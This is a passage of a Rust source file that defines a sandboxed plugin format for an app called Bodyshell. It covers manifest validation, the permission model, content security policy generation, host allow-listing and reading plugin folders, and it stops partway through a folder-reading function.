//! Plugins: code that an agent (or a person) writes to add to the app, run in a box.
//!
//! A plugin is a folder of text files, `custom/plugins/<id>/`:
//!
//! | File | What it holds |
//! | --- | --- |
//! | `bodyshell.plugin.json` | The manifest: id, version, the words' keys, what it asks for (`permissions`), what it adds (`contributes`) |
//! | `locales/en.json`, `locales/fr.json` | Its words in English and in French: every `%key%` of the manifest is in both |
//! | `index.html`, `*.js`, `*.css` … | Its code: a page per panel, run in a web view of its own |
//!
//! It adds **panels** (pages in the navigation pane, drawn by its own web page), **commands** (a key, a button, a
//! list of the app's actions or a call to its code) and **tools** (functions an agent calls through the app's MCP
//! server). Its code reaches the app only through the bridge (`window.bodyshell`), which answers only what the person
//! granted: each plugin page has its own origin (`http://<id>.plugins.bodyshell.localhost/`), a content security policy
//! built from its permissions (no connection but to the hosts it named), and no way to navigate away.
//!
//! An agent writes a **draft** (`custom/plugins/.drafts/<id>/`), which runs only in a preview with nothing granted,
//! then asks to install it: the person sees what it asks for and allows it (a consent, kept in `.pending/` until
//! answered). Installing, updating, turning on or off and removing go through the change engine like any change of
//! the layer: journaled, and undone from the journal. `bodyshell.lock.json` keeps, for each plugin, its version, a
//! SHA-256 of each of its files and the permissions granted.
//!
//! This module is the format: reading and checking a plugin, its permissions, its content security policy, its files
//! for the change engine, the lock file, the drafts, the consents waiting, its storage and its log. The app runs the
//! plugins (`crate::plugins`); the MCP server writes them (`super::mcp`).

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use std::sync::RwLock;
use std::time::{SystemTime, UNIX_EPOCH};

use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use sha2::{Digest, Sha256};

use super::changes::Edit;
use super::{Issue, has_error, path_in};
use crate::i18n::{self, Lang, tr, tr_with};

/// Where the installed plugins live, one folder each.
pub const PLUGINS: &str = "custom/plugins";
/// The drafts an agent is writing: not journaled, never run but in a preview.
pub const DRAFTS: &str = "custom/plugins/.drafts";
/// The installs waiting for the person's consent, one file each.
pub const PENDING: &str = "custom/plugins/.pending";
/// Each plugin's storage and log, outside the layer (not journaled; kept across updates).
pub const DATA: &str = "plugin-data";
/// The manifest's name in a plugin's folder.
pub const MANIFEST: &str = "bodyshell.plugin.json";
pub const LOCALE_EN: &str = "locales/en.json";
pub const LOCALE_FR: &str = "locales/fr.json";
/// The version of the manifest's format.
pub const MANIFEST_VERSION: u64 = 1;
/// The version of the bridge a plugin talks to.
pub const API_VERSION: &str = "1.0";

/// At most this many files in a plugin, this many bytes in one, this many in all.
pub const MAX_FILES: usize = 64;
pub const MAX_FILE: usize = 512 * 1024;
pub const MAX_TOTAL: usize = 4 * 1024 * 1024;
const MAX_PANELS: usize = 8;
const MAX_COMMANDS: usize = 32;
const MAX_TOOLS: usize = 16;
/// The most a plugin's storage holds, in bytes of JSON.
pub const STORAGE_LIMIT: usize = 1024 * 1024;
/// The lines of a plugin's log that are kept.
pub const LOG_KEEP: usize = 300;

/// The kinds of files a plugin may hold: text only, read by the agent and by the person.
pub const EXTENSIONS: [&str; 9] = ["html", "js", "mjs", "css", "json", "svg", "md", "txt", "csv"];

/// The icons a plugin may name for itself and its panels (Lucide's names).
pub const ICONS: [&str; 40] = [
    "puzzle", "timer", "clock", "calendar", "list-checks", "notebook-pen", "sticky-note", "calculator", "chart-bar", "chart-line",
    "globe", "music", "image", "palette", "star", "heart", "bookmark", "sparkles", "square-terminal", "code", "database", "file-text",
    "folder", "cloud", "sun", "moon", "zap", "flask-conical", "book-open", "bell", "hourglass", "kanban", "rss", "newspaper", "coffee",
    "leaf", "map", "target", "trophy", "wallet",
];

// ---------------------------------------------------------------- permissions

/// What a plugin may reach outside its box, granted by the person.
#[derive(Clone, Debug, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum Permission {
    /// A key-value store of its own (and the browser's storage of its own origin).
    Storage,
    /// Toasts in the app.
    Notifications,
    ClipboardWrite,
    ClipboardRead,
    /// The files the person picks in a dialog, for that one call.
    FsPick,
    /// Requests to one host (`api.example.com`, `*.example.com`, `localhost:8080`), over HTTPS.
    Net(String),
    /// A message into the conversation, labelled as the plugin's.
    AgentPrompt,
    /// Reading the conversation.
    AgentContext,
    /// Changing one of the app's settings (by its key, among those an agent may set).
    SettingsWrite(String),
}

impl Permission {
    /// Reads a permission as a manifest writes it; `settings.write:a,b` gives one per key.
    pub fn parse(s: &str) -> Result<Vec<Permission>, String> {
        use Permission::*;
        Ok(vec![match s {
            "storage" => Storage,
            "notifications" => Notifications,
            "clipboard.write" => ClipboardWrite,
            "clipboard.read" => ClipboardRead,
            "fs.pick" => FsPick,
            "agent.prompt" => AgentPrompt,
            "agent.context" => AgentContext,
            _ => {
                if let Some(host) = s.strip_prefix("net:") {
                    let host = host.trim().to_lowercase();
                    if !valid_host(&host) {
                        return Err(format!("\"{s}\": net: takes one host, such as net:api.example.com, net:*.example.com or net:localhost:8080 (no scheme, no path)"));
                    }
                    return Ok(vec![Net(host)]);
                }
                if let Some(keys) = s.strip_prefix("settings.write:") {
                    let mut out = Vec::new();
                    for key in keys.split(',').map(str::trim) {
                        if !super::mcp::SETTABLE.contains(&key) {
                            return Err(format!("\"{key}\" is no setting a plugin may change (they are {})", super::mcp::SETTABLE.join(", ")));
                        }
                        out.push(SettingsWrite(key.to_string()));
                    }
                    return Ok(out);
                }
                if s.starts_with("fs.read:") || s.starts_with("fs.write:") {
                    return Err(format!("\"{s}\" is not in this version of Bodyshell: use fs.pick, where the person picks the files"));
                }
                if s.starts_with("process") {
                    return Err("plugins cannot run programs: that stays in developer mode".into());
                }
                return Err(format!(
                    "\"{s}\" is no permission (they are storage, notifications, clipboard.write, clipboard.read, fs.pick, net:<host>, agent.prompt, agent.context, settings.write:<keys>)"
                ));
            }
        }])
    }

    /// The permission as the lock file and the bridge name it.
    pub fn name(&self) -> String {
        use Permission::*;
        match self {
            Storage => "storage".into(),
            Notifications => "notifications".into(),
            ClipboardWrite => "clipboard.write".into(),
            ClipboardRead => "clipboard.read".into(),
            FsPick => "fs.pick".into(),
            Net(h) => format!("net:{h}"),
            AgentPrompt => "agent.prompt".into(),
            AgentContext => "agent.context".into(),
            SettingsWrite(k) => format!("settings.write:{k}"),
        }
    }

    /// Whether the person is asked for it (the others are harmless, or the dialog that uses them is the consent).
    pub fn asked(&self) -> bool {
        !matches!(self, Permission::Storage | Permission::Notifications | Permission::ClipboardWrite | Permission::FsPick)
    }

    /// Whether it reads something private: the consent marks it.
    pub fn sensitive(&self) -> bool {
        matches!(self, Permission::AgentContext | Permission::ClipboardRead)
    }

    /// The permission in plain words, in the interface's language.
    pub fn words(&self) -> String {
        use Permission::*;
        match self {
            Storage => tr("Keep its own data").into(),
            Notifications => tr("Show notifications").into(),
            ClipboardWrite => tr("Copy text to the clipboard").into(),
            ClipboardRead => tr("Read the clipboard").into(),
            FsPick => tr("Open the files you pick").into(),
            Net(host) => tr_with("Connect to {host}", &[("host", host)]),
            AgentPrompt => tr("Send messages into the conversation").into(),
            AgentContext => tr("Read the conversation").into(),
            SettingsWrite(key) => tr_with("Change the setting “{key}”", &[("key", key)]),
        }
    }
}

/// A host a plugin may reach: lower case letters, digits, hyphens and dots, `localhost` or a name with a dot, a
/// leading `*.` for every subdomain, an optional port.
fn valid_host(host: &str) -> bool {
    let (name, port) = match host.rsplit_once(':') {
        Some((n, p)) => (n, Some(p)),
        None => (host, None),
    };
    if port.is_some_and(|p| p.is_empty() || p.len() > 5 || !p.chars().all(|c| c.is_ascii_digit())) {
        return false;
    }
    let name = name.strip_prefix("*.").unwrap_or(name);
    let labels: Vec<&str> = name.split('.').collect();
    let label_ok = |l: &&str| !l.is_empty() && l.len() <= 63 && !l.starts_with('-') && !l.ends_with('-') && l.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-');
    !name.is_empty() && name.len() <= 253 && labels.iter().all(label_ok) && (labels.len() >= 2 || name == "localhost")
}

/// The permissions as names, one per setting key.
pub fn names(perms: &[Permission]) -> BTreeSet<String> {
    perms.iter().map(Permission::name).collect()
}

/// The content security policy of a plugin's pages: its own files, inline scripts and styles, images and media from
/// itself (and `data:`/`blob:`), connections to itself and to the hosts it was granted; no frame, no form, no plugin
/// object, no base. Pure.
pub fn csp(perms: &[Permission]) -> String {
    let hosts: Vec<String> = perms
        .iter()
        .filter_map(|p| match p {
            Permission::Net(h) if h == "localhost" || h.starts_with("localhost:") => Some(format!("http://{h} https://{h}")),
            Permission::Net(h) => Some(format!("https://{h}")),
            _ => None,
        })
        .collect();
    let net = if hosts.is_empty() { String::new() } else { format!(" {}", hosts.join(" ")) };
    format!(
        "default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:{net}; \
         font-src 'self' data:; media-src 'self' data: blob:{net}; connect-src 'self'{net}; worker-src 'self'; frame-src 'none'; \
         child-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'"
    )
}

/// The protocol a plugin's pages come through: `<id>.plugins.bodyshell` (`<id>.drafts.bodyshell` for a draft's preview).
pub fn scheme(id: &str, draft: bool) -> String {
    format!("{id}.{}.bodyshell", if draft { "drafts" } else { "plugins" })
}

/// Where a plugin's pages are served from. (WebView2 only takes `http(s)` addresses: wry maps `<scheme>://` to
/// `http://<scheme>.localhost/` there.)
pub fn origin(id: &str, draft: bool) -> String {
    let s = scheme(id, draft);
    if cfg!(windows) { format!("http://{s}.localhost") } else { format!("{s}://localhost") }
}

// ---------------------------------------------------------------- the manifest

/// A page in the navigation pane, drawn by one of the plugin's pages.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Panel {
    pub id: String,
    /// `%key%` of its title.
    pub title: String,
    /// Its page, a file of the plugin (`index.html`).
    pub entry: String,
    pub icon: Option<String>,
}

/// Something the person (a key, a button) or another plugin runs.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Command {
    pub id: String,
    pub title: String,
    /// A key that runs it (as `keybindings.json` writes keys).
    pub key: Option<String>,
    /// The app's actions it runs, in order (`page.chat` …); none: the plugin's code runs it.
    pub run: Option<Vec<String>>,
}

/// A function the agent calls through the app's MCP server, run by the plugin's code.
#[derive(Clone, Debug, PartialEq)]
pub struct Tool {
    pub name: String,
    pub description: String,
    pub input_schema: Value,
    /// It changes or removes something: the person is asked before each call.
    pub destructive: bool,
}

#[derive(Clone, Debug, PartialEq)]
pub struct Manifest {
    pub id: String,
    pub version: String,
    pub name: String,
    pub description: Option<String>,
    pub icon: Option<String>,
    pub permissions: Vec<Permission>,
    pub panels: Vec<Panel>,
    pub commands: Vec<Command>,
    pub tools: Vec<Tool>,
}

/// A plugin's words, in each language.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Strings {
    pub en: BTreeMap<String, String>,
    pub fr: BTreeMap<String, String>,
}

impl Strings {
    /// A manifest's text in a language: a `%key%` gives the words, anything else stays as it is.
    pub fn text_in(&self, s: &str, lang: Lang) -> String {
        let Some(key) = s.strip_prefix('%').and_then(|k| k.strip_suffix('%')) else { return s.to_string() };
        let table = match lang {
            Lang::En => &self.en,
            Lang::Fr => &self.fr,
        };
        table.get(key).or_else(|| self.en.get(key)).cloned().unwrap_or_else(|| s.to_string())
    }

    pub fn text(&self, s: &str) -> String {
        self.text_in(s, i18n::lang())
    }
}

/// A plugin's files: each path in the folder (with `/`) and its text.
pub type Files = BTreeMap<String, String>;

/// An id: lower case letters, digits and hyphens, starting with a letter, 2 to 32 characters. Pure.
pub fn valid_id(id: &str) -> bool {
    (2..=32).contains(&id.len())
        && id.starts_with(|c: char| c.is_ascii_lowercase())
        && !id.ends_with('-')
        && id.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
}

/// A name of a panel or a command: like an id, from 1 character.
fn valid_name(id: &str) -> bool {
    (1..=32).contains(&id.len()) && id.starts_with(|c: char| c.is_ascii_lowercase()) && id.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
}

/// A tool's name: lower case letters, digits and `_`, starting with a letter, up to 24 characters (the MCP server
/// names it `<plugin>__<tool>`).
fn valid_tool_name(name: &str) -> bool {
    (1..=24).contains(&name.len()) && name.starts_with(|c: char| c.is_ascii_lowercase()) && name.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
}

/// A file's path in a plugin: parts of letters, digits, `.`, `_` and `-`, none starting with a dot, at most 4 deep, a
/// kind of text file. Pure.
pub fn valid_path(rel: &str) -> Result<(), String> {
    let parts: Vec<&str> = rel.split('/').collect();
    if rel.is_empty() || parts.len() > 4 {
        return Err(format!("\"{rel}\": a path inside the plugin, at most 4 folders deep, with /"));
    }
    for part in &parts {
        if part.is_empty() || part.starts_with('.') || part.len() > 64 || !part.chars().all(|c| c.is_ascii_alphanumeric() || "._-".contains(c)) {
            return Err(format!("\"{rel}\": each part is letters, digits, . _ - and starts with no dot"));
        }
    }
    let ext = rel.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase()).unwrap_or_default();
    if !EXTENSIONS.contains(&ext.as_str()) {
        return Err(format!("\"{rel}\": a plugin holds text files only ({})", EXTENSIONS.join(", ")));
    }
    Ok(())
}

/// What a file is, for the web view. Pure.
#[cfg_attr(not(any(windows, target_os = "macos")), allow(dead_code))]
pub fn mime_for(rel: &str) -> &'static str {
    match rel.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase()).as_deref() {
        Some("html") => "text/html; charset=utf-8",
        Some("js") | Some("mjs") => "text/javascript; charset=utf-8",
        Some("css") => "text/css; charset=utf-8",
        Some("json") => "application/json; charset=utf-8",
        Some("svg") => "image/svg+xml",
        Some("csv") => "text/csv; charset=utf-8",
        Some("md") => "text/markdown; charset=utf-8",
        _ => "text/plain; charset=utf-8",
    }
}

/// A `%key%` reference, or why the text is none.
fn reference(s: &str) -> Option<&str> {
    let key = s.strip_prefix('%')?.strip_suffix('%')?;
    (!key.is_empty() && key.len() <= 64 && key.chars().all(|c| c.is_ascii_alphanumeric() || "._-".contains(c))).then_some(key)
}

/// Reads a locale file: a flat object of words.
fn parse_locale(rel: &str, at: &str, text: &str, issues: &mut Vec<Issue>) -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
    let v = match super::parse_json(rel, text) {
        Ok(v) => v,
        Err(e) => {
            issues.push(Issue::error(at, e.message));
            return out;
        }
    };
    for (k, v) in v.as_object().into_iter().flatten() {
        if k == "$schema" {
            continue;
        }
        match v.as_str() {
            Some(s) if s.chars().count() <= 300 && !s.trim().is_empty() => {
                out.insert(k.clone(), s.to_string());
            }
            _ => issues.push(Issue::error(format!("{at}: {k}"), "each entry is a text of 1 to 300 characters")),
        }
    }
    out
}

/// What checking a plugin found: its manifest and words when they could be read, and the issues.
#[derive(Clone, Debug, Default)]
pub struct Checked {
    pub manifest: Option<Manifest>,
    pub strings: Strings,
    pub issues: Vec<Issue>,
}

impl Checked {
    pub fn ok(&self) -> bool {
        self.manifest.is_some() && !has_error(&self.issues)
    }
}

/// Checks a plugin's files, for the folder `id`: the files themselves, the manifest, its words in both languages, its
/// pages; and, as warnings, what its code reaches that its permissions will not let through. Pure.
pub fn check(files: &Files, id: &str, place: &str) -> Checked {
    let mut issues = Vec::new();
    let at = |rel: &str| format!("{place}/{rel}");
    // ---- the files
    if files.len() > MAX_FILES {
        issues.push(Issue::error(place, format!("{} files: a plugin holds at most {MAX_FILES}", files.len())));
    }
    let total: usize = files.values().map(String::len).sum();
    if total > MAX_TOTAL {
        issues.push(Issue::error(place, format!("{total} bytes: a plugin holds at most {MAX_TOTAL} in all")));
    }
    for (rel, text) in files {
        if let Err(e) = valid_path(rel) {
            issues.push(Issue::error(at(rel), e));
        } else if text.len() > MAX_FILE {
            issues.push(Issue::error(at(rel), format!("{} bytes: a file holds at most {MAX_FILE}", text.len())));
        }
    }
    // ---- the words
    let mut strings = Strings::default();
    for (rel, table) in [(LOCALE_EN, &mut strings.en), (LOCALE_FR, &mut strings.fr)] {
        match files.get(rel) {
            Some(text) => *table = parse_locale(rel, &at(rel), text, &mut issues),
            None => issues.push(Issue::error(at(rel), "missing: a plugin has its words in English and in French")),
        }
    }
    // ---- the manifest
    let Some(text) = files.get(MANIFEST) else {
        issues.push(Issue::error(at(MANIFEST), "missing: every plugin has a manifest"));
        return Checked { manifest: None, strings, issues };
    };
    let mat = at(MANIFEST);
    let v = match super::parse_json(MANIFEST, text) {
        Ok(v) => v,
        Err(e) => {
            issues.push(Issue::error(&mat, e.message));
            return Checked { manifest: None, strings, issues };
        }
    };
    let errors_before = issues.iter().filter(|i| i.error).count();
    let o = v.as_object().cloned().unwrap_or_default();
    for key in o.keys() {
        if !["$schema", "manifestVersion", "id", "version", "name", "description", "icon", "engines", "permissions", "contributes"].contains(&key.as_str()) {
            issues.push(Issue::warning(format!("{mat}: {key}"), "unknown key, left out"));
        }
    }
    match o.get("manifestVersion").and_then(Value::as_u64) {
        Some(MANIFEST_VERSION) | None => {}
        Some(n) => issues.push(Issue::error(format!("{mat}: manifestVersion"), format!("{n}: this app reads manifest version {MANIFEST_VERSION}"))),
    }
    let text_of = |key: &str| o.get(key).and_then(Value::as_str).map(str::to_string);
    // a text the person reads: a %key% found in both languages
    let words = |value: Option<String>, where_: String, needed: bool, issues: &mut Vec<Issue>| -> Option<String> {
        let Some(s) = value else {
            if needed {
                issues.push(Issue::error(where_, "missing: a %key% of locales/en.json and locales/fr.json"));
            }
            return None;
        };
        let Some(key) = reference(&s) else {
            issues.push(Issue::error(where_, format!("\"{s}\": write a %key% and put the words in locales/en.json and locales/fr.json")));
            return None;
        };
        for (lang, table) in [("en", &strings.en), ("fr", &strings.fr)] {
            if !table.contains_key(key) {
                issues.push(Issue::error(where_.clone(), format!("%{key}% is missing from locales/{lang}.json")));
            }
        }
        Some(s)
    };
    let pid = text_of("id").unwrap_or_default();
    if !valid_id(&pid) {
        issues.push(Issue::error(format!("{mat}: id"), "lower case letters, digits and hyphens, starting with a letter, 2 to 32 characters"));
    } else if pid != id {
        issues.push(Issue::error(format!("{mat}: id"), format!("\"{pid}\" differs from its folder's name \"{id}\"")));
    }
    let version = text_of("version").unwrap_or_default();
    if semver(&version).is_none() {
        issues.push(Issue::error(format!("{mat}: version"), "a version such as 1.0.0 (major.minor.patch)"));
    }
    let name = words(text_of("name"), format!("{mat}: name"), true, &mut issues);
    let description = words(text_of("description"), format!("{mat}: description"), false, &mut issues);
    let icon_of = |v: Option<&Value>, where_: String, issues: &mut Vec<Issue>| -> Option<String> {
        let s = v?.as_str().unwrap_or_default();
        if ICONS.contains(&s) {
            Some(s.to_string())
        } else {
            issues.push(Issue::warning(where_, format!("\"{s}\" is no icon of the app; the puzzle piece is used (icons: {})", ICONS.join(", "))));
            None
        }
    };
    let icon = icon_of(o.get("icon"), format!("{mat}: icon"), &mut issues);
    if let Some(e) = o.get("engines").and_then(|e| e.get("bodyshell")) {
        match e.as_str() {
            Some(range) if !engine_ok(range) => issues.push(Issue::error(format!("{mat}: engines.bodyshell"), format!("\"{range}\": this app is {} (bridge {API_VERSION})", env!("CARGO_PKG_VERSION")))),
            Some(_) => {}
            None => issues.push(Issue::error(format!("{mat}: engines.bodyshell"), "a range such as >=0.1 or ^0.1")),
        }
    }
    // ---- permissions
    let mut permissions: Vec<Permission> = Vec::new();
    match o.get("permissions") {
        None => {}
        Some(Value::Array(list)) => {
            for p in list {
                match p.as_str().map(Permission::parse) {
                    Some(Ok(ps)) => {
                        for p in ps {
                            if !permissions.contains(&p) {
                                permissions.push(p);
                            }
                        }
                    }
                    Some(Err(e)) => issues.push(Issue::error(format!("{mat}: permissions"), e)),
                    None => issues.push(Issue::error(format!("{mat}: permissions"), "a list of names")),
                }
            }
        }
        Some(_) => issues.push(Issue::error(format!("{mat}: permissions"), "a list of names, such as [\"storage\", \"net:api.example.com\"]")),
    }
    permissions.sort();
    // ---- contributions
    let c = o.get("contributes").and_then(Value::as_object).cloned().unwrap_or_default();
    for key in c.keys() {
        if !["panels", "commands", "tools"].contains(&key.as_str()) {
            let later = ["homeTiles", "statusItems", "contextMenu", "artifactKinds", "themes", "settings"].contains(&key.as_str());
            issues.push(Issue::warning(format!("{mat}: contributes.{key}"), if later { "not in this version of Bodyshell (panels, commands and tools are), left out" } else { "unknown contribution, left out" }));
        }
    }
    let list = |key: &str, max: usize, issues: &mut Vec<Issue>| -> Vec<Value> {
        match c.get(key) {
            None => Vec::new(),
            Some(Value::Array(a)) if a.len() <= max => a.clone(),
            Some(Value::Array(_)) => {
                issues.push(Issue::error(format!("{mat}: contributes.{key}"), format!("at most {max}")));
                Vec::new()
            }
            Some(_) => {
                issues.push(Issue::error(format!("{mat}: contributes.{key}"), "a list"));
                Vec::new()
            }
        }
    };
    let mut panels = Vec::new();
    for (i, p) in list("panels", MAX_PANELS, &mut issues).iter().enumerate() {
        let w = format!("{mat}: contributes.panels[{i}]");
        let pid = p.get("id").and_then(Value::as_str).unwrap_or_default();
        if !valid_name(pid) {
            issues.push(Issue::error(format!("{w}.id"), "lower case letters, digits and hyphens, starting with a letter"));
            continue;
        }
        if panels.iter().any(|q: &Panel| q.id == pid) {
            issues.push(Issue::error(format!("{w}.id"), format!("\"{pid}\" is given twice")));
            continue;
        }
        let title = words(p.get("title").and_then(Value::as_str).map(str::to_string), format!("{w}.title"), true, &mut issues);
        let entry = p.get("entry").and_then(Value::as_str).unwrap_or("index.html").to_string();
        if !entry.ends_with(".html") || !files.contains_key(&entry) {
            issues.push(Issue::error(format!("{w}.entry"), format!("\"{entry}\" is no .html file of the plugin")));
            continue;
        }
        let icon = icon_of(p.get("icon"), format!("{w}.icon"), &mut issues);
        if let Some(title) = title {
            panels.push(Panel { id: pid.to_string(), title, entry, icon });
        }
    }
    let mut commands = Vec::new();
    for (i, cmd) in list("commands", MAX_COMMANDS, &mut issues).iter().enumerate() {
        let w = format!("{mat}: contributes.commands[{i}]");
        let cid = cmd.get("id").and_then(Value::as_str).unwrap_or_default();
        if !valid_name(cid) {
            issues.push(Issue::error(format!("{w}.id"), "lower case letters, digits and hyphens, starting with a letter"));
            continue;
        }
        if commands.iter().any(|q: &Command| q.id == cid) {
            issues.push(Issue::error(format!("{w}.id"), format!("\"{cid}\" is given twice")));
            continue;
        }
        let title = words(cmd.get("title").and_then(Value::as_str).map(str::to_string), format!("{w}.title"), true, &mut issues);
        let key = match cmd.get("key").map(|k| k.as_str().map(super::keys::parse_chord)) {
            None => None,
            Some(Some(Ok(chord))) if super::keys::reserved(&chord).is_some() => {
                issues.push(Issue::error(format!("{w}.key"), "this key is kept for the app or for text fields"));
                None
            }
            Some(Some(Ok(chord))) => Some(chord.0),
            Some(Some(Err(e))) => {
                issues.push(Issue::error(format!("{w}.key"), e));
                None
            }
            Some(None) => {
                issues.push(Issue::error(format!("{w}.key"), "a key such as ctrl+alt+p"));
                None
            }
        };
        let run = match cmd.get("run") {
            None => {
                if panels.is_empty() {
                    issues.push(Issue::error(format!("{w}.run"), "a command without \"run\" goes to the plugin's code, which runs in a panel: add a panel, or list the app's actions in \"run\""));
                }
                None
            }
            Some(v) => {
                let names: Vec<String> = match v {
                    Value::String(s) => vec![s.clone()],
                    Value::Array(a) => a.iter().filter_map(|n| n.as_str().map(str::to_string)).collect(),
                    _ => Vec::new(),
                };
                // (its own panels too, which the app knows only once it is installed)
                let own = |n: &str| n.strip_prefix("page.plugin:").and_then(|r| r.split_once('/')).is_some_and(|(of, panel)| of == id && panels.iter().any(|p: &Panel| p.id == panel));
                let bad: Vec<&String> = names.iter().filter(|n| super::keys::Action::parse_builtin(n).is_none() && !own(n)).collect();
                if names.is_empty() || names.len() > 10 || !bad.is_empty() {
                    issues.push(Issue::error(format!("{w}.run"), "1 to 10 of the app's actions (page.<id>, page.plugin:<this plugin>/<panel>, pane.toggle, pane.entry-<n>, theme.toggle, history.undo, layer.reload)"));
                }
                Some(names)
            }
        };
        if let Some(title) = title {
            commands.push(Command { id: cid.to_string(), title, key, run });
        }
    }
    let mut tools = Vec::new();
    for (i, t) in list("tools", MAX_TOOLS, &mut issues).iter().enumerate() {
        let w = format!("{mat}: contributes.tools[{i}]");
        let name = t.get("name").and_then(Value::as_str).unwrap_or_default();
        if !valid_tool_name(name) {
            issues.push(Issue::error(format!("{w}.name"), "lower case letters, digits and _, starting with a letter, up to 24 characters"));
            continue;
        }
        if tools.iter().any(|q: &Tool| q.name == name) {
            issues.push(Issue::error(format!("{w}.name"), format!("\"{name}\" is given twice")));
            continue;
        }
        let description = t.get("description").and_then(Value::as_str).unwrap_or_default().trim().to_string();
        if description.is_empty() || description.chars().count() > 300 {
            issues.push(Issue::error(format!("{w}.description"), "what the tool does, for the agent: 1 to 300 characters, in English"));
            continue;
        }
        let input_schema = t.get("inputSchema").cloned().unwrap_or_else(|| json!({ "type": "object", "properties": {} }));
        if input_schema.get("type").and_then(Value::as_str) != Some("object") {
            issues.push(Issue::error(format!("{w}.inputSchema"), "a JSON Schema of \"type\": \"object\""));
            continue;
        }
        if panels.is_empty() {
            issues.push(Issue::error(w.clone(), "a tool runs in the plugin's code, which runs in a panel: add a panel"));
        }
        tools.push(Tool { name: name.to_string(), description, input_schema, destructive: t.get("destructive").and_then(Value::as_bool).unwrap_or(false) });
    }
    if panels.is_empty() && commands.is_empty() && tools.is_empty() {
        issues.push(Issue::error(format!("{mat}: contributes"), "a plugin adds at least one panel, command or tool"));
    }
    // ---- what the code reaches (warnings: the policy blocks it anyway)
    for (rel, text) in files {
        if !(rel.ends_with(".js") || rel.ends_with(".mjs") || rel.ends_with(".html") || rel.ends_with(".css")) {
            continue;
        }
        for host in hosts_in(text) {
            if !permissions.iter().any(|p| matches!(p, Permission::Net(h) if host_covered(h, &host))) {
                issues.push(Issue::warning(at(rel), format!("reaches {host}, which its permissions do not let through: add \"net:{host}\", or the request is blocked")));
            }
        }
        if text.contains("eval(") || text.contains("new Function(") {
            issues.push(Issue::warning(at(rel), "eval and new Function are blocked in a plugin's pages"));
        }
        if text.contains("window.open(") {
            issues.push(Issue::warning(at(rel), "window.open is refused: a plugin's page stays in its panel"));
        }
    }
    let manifest = (issues.iter().filter(|i| i.error).count() == errors_before && valid_id(&pid) && pid == id && semver(&version).is_some()).then(|| Manifest {
        id: pid.clone(),
        version: version.clone(),
        name: name.clone().unwrap_or_default(),
        description,
        icon,
        permissions,
        panels,
        commands,
        tools,
    });
    Checked { manifest: manifest.filter(|_| name.is_some()), strings, issues }
}

/// The hosts a text names in `http(s)://` addresses (not those in the W3C's namespaces, which are no requests). Pure.
pub fn hosts_in(text: &str) -> BTreeSet<String> {
    let mut out = BTreeSet::new();
    for scheme in ["https://", "http://"] {
        let mut rest = text;
        while let Some(i) = rest.find(scheme) {
            rest = &rest[i + scheme.len()..];
            let host: String = rest.chars().take_while(|c| c.is_ascii_alphanumeric() || ".-:".contains(*c)).collect::<String>().to_lowercase();
            let host = host.trim_end_matches(['.', ':']).to_string();
            if host.contains('.') && !host.starts_with("www.w3.org") && !host.ends_with(".localhost") && valid_host(&host) {
                out.insert(host);
            }
        }
    }
    out
}

/// Whether a granted host lets a request to `host` through. Pure.
pub fn host_covered(granted: &str, host: &str) -> bool {
    match granted.strip_prefix("*.") {
        Some(domain) => host.ends_with(&format!(".{domain}")),
        None => granted == host,
    }
}

/// `major.minor.patch`. Pure.
pub fn semver(v: &str) -> Option<(u64, u64, u64)> {
    let mut parts = v.split('.').map(|p| p.parse::<u64>().ok());
    let out = (parts.next()??, parts.next()??, parts.next()??);
    parts.next().is_none().then_some(out)
}

/// Whether this app meets a range: `*`, `>=X.Y[.Z]`, `^X.Y[.Z]`. Pure.
pub fn engine_ok(range: &str) -> bool {
    let app = semver(env!("CARGO_PKG_VERSION")).unwrap_or((0, 0, 0));
    let read = |s: &str| {
        let mut p = s.trim().split('.').map(|n| n.parse::<u64>().ok());
        Some((p.next()??, p.next().flatten().unwrap_or(0), p.next().flatten().unwrap_or(0)))
    };
    let range = range.trim();
    if range == "*" {
        return true;
    }
    if let Some(v) = range.strip_prefix(">=").and_then(read) {
        return app >= v;
    }
    if let Some(v) = range.strip_prefix('^').and_then(read) {
        // ^0.y: the same minor; ^x (x > 0): the same major
        return app >= v && if v.0 == 0 { app.0 == 0 && app.1 == v.1 } else { app.0 == v.0 };
    }
    false
}

// ---------------------------------------------------------------- files on disk

/// Reads a plugin's folder: its text files. A file that cannot be a plugin's (too big, not text) is an issue.
pub fn read_folder(dir: &Path, place: &str) -> (Files, Vec<Issue>) {
    let mut files = Files::new();
    let mut issues = Vec::new();
    fn walk(dir: &Path, prefix: &str, depth: usize, files: &mut Files, issues: &mut Vec<Issue>, place: &str) {
        let Ok(entries) = std::fs::read_dir(dir) else { return };
        let mut entries: Vec<_> = entries.flatten().collect();
        entries.sort_by_key(|e| e.file_name());
        for e in entries {
            let name = e.file_name().to_string_lossy().into_owned();
            let rel = if prefix.is_empty() { name.clone() } else { format!("{prefix}/{name}") };
            let Ok(kind) = e.file_type() else { continue };
            if kind.is_dir() {
                if depth < 4 && !name.starts_with('.') {
                    walk(&e.path(), &rel, depth + 1, files, issues, place);
                } else {
                    issues.push(Issue::error(format!("{place}/{rel}"), "a folder a plugin may not hold (too deep, or starting with a dot)"));
                }
                continue;
            }
            if files.len() > MAX_FILES {
                return;
            }
            match e.metadata().map(|m| m.len() as usize) {
                Ok(n) if n > MAX_FILE => issues.push(Issue::error(format!("{place}/{rel}"), format!("{n} bytes: a file holds at most {MAX_FILE}"))),
                _ => match std::fs::read(e.path()).map(String::from_utf8) {
                    Ok(Ok(text)) => {
                        files.insert(rel, text);
                    }
                    _ => issues.push(Issue::error(format!("{place}/{rel}"), "not a text file: a plugin holds text files only")),
                },
            }
        }
    }
